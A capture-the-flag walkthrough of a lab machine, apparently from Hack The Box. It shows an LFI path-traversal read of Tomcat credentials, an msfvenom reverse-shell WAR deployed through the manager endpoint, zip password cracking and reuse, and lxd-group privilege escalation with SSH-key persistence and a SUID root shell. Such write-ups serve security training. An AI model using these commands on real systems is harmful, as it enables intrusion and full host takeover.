IP: 10.129.151.3

nmap:

![](<images/Pasted image 20261216133003.png>)



website:

![](<images/Pasted image 20261216134405.png>)

![](<images/Pasted image 20261216134549.png>)



the initial website is vulnerable to a LFI vulnerabilty

![](<images/Pasted image 20261216141545.png>)

looking at the tomcat webserver we see a interesting file at /etc/tomcat9/tomcat-users.xml


after a lot of research and watching videos we can find the tomcat-users.xml config file at

```http
../../../../../../usr/share/tomcat9/etc/tomcat-users.xml
```


and we get the managers password 

![](<images/Pasted image 20261216151703.png>)

tomcat:$3cureP4s5w0rd123!

we and do some more research on tomcat and do some pocking around with what we can do with the manager role, we can see we can deploy instances to the tomcat server, through this url

```http
http://megahosting.htb:8080/manager/text/deploy
```

doing some research we can see that this endpoint takes .war file which If im not mistaken are JSP files, we can then use msfvenom to create a malicious war file and upload it to get a shell

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.17.137 LPORT=5555 -f war -o shell.war
```

then we can upload that war file to the tomcat server 

``` bash
curl -v -u tomcat:'$3cureP4s5w0rd123!' --upload-file shell.war "http://megahosting.htb:8080/manager/text/deploy?path=/myapp&update=true"
```

and we can just navigate to /myapp to trigger it and get a shell as tomcat

![](<images/Pasted image 20261216153657.png>)


doing some enumeration we can find a backup zip file made by our target user in /var/www/html/files

![](<images/Pasted image 20261216154635.png>)


we can download that file and see that its password protected, we can crack that password easily with john and see whats inside

![](<images/Pasted image 20261216154810.png>)

the zip file has nothing for us but as a hail mary we can try that password as the user

![](<images/Pasted image 20261216155054.png>)

ssh looks like its only allowed using ssh keys so we can try su - ash in out revshell and we can log in as ash and grab user flag

![](<images/Pasted image 20261216155143.png>)


## Privesc


no sudo
we can look at ash's groups and we see that she's part of some interesting groups

![](<images/Pasted image 20261216155639.png>)

doing some research we can see that we can leverage the lxd group to mount an image and take root control

we can read a hacktricks blog that will help us accomplish this privesc
https://hacktricks.wiki/en/linux-hardening/user-information/interesting-groups-linux-pe/lxd-privilege-escalation.html

we first start by creating a alpine image using a github tool called distrobuilder

we can pull a alpine.yaml from github and run the following command to build

```bash
sudo /home/kali/go/bin/distrobuilder build-incus alpine.yaml -o image.release=3.18 -o image.architecture=x86_64
```

that will give us 2 files, incus.tar.xz and rootfs.squashfs we have to download both on the machine

once both files are in the target we run lxc to import them using the following commads

```bash
#import
lxc image import incus.tar.xz rootfs.squashfs --alias alpine

#check
lxc image list
```

![](<images/Pasted image 20261216161656.png>)


if we attempt to create a container and we get the following error

```bash
lxc init alpine privesc -c security.privileged=true
```
Error: No storage pool found. Please create a new storage pool

we can run lxd init and set up a default storage pool then run it again

![](<images/Pasted image 20261216162046.png>)

once created we can mount it root with the following command


```bash
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
```

then we can start it and execute a shell as root

```bash
lxc start privesc
```

once the container is started we can take full control of root in 2 ways that I know

1: execute the container and inside /mnt/root we will have full control of the machine
![](<images/Pasted image 20261216163032.png>)

we can then go to root and add our own ssh key to the authorized_keys of root and we'll have full persistant control of root

![](<images/Pasted image 20261216162932.png>)

Path 2:

from ash we can use lxc to create a /rootbash script through the container and give everyone execute permissions

```bash
lxc exec privesc -- /bin/sh -c 'cp /mnt/root/bin/bash /mnt/root/rootbash && chmod 4755 /mnt/root/rootbash'
```


once that root bash is in place we can run:

```bash
/rootbash -p
```

and we get control of root

![](<images/Pasted image 20261216163454.png>)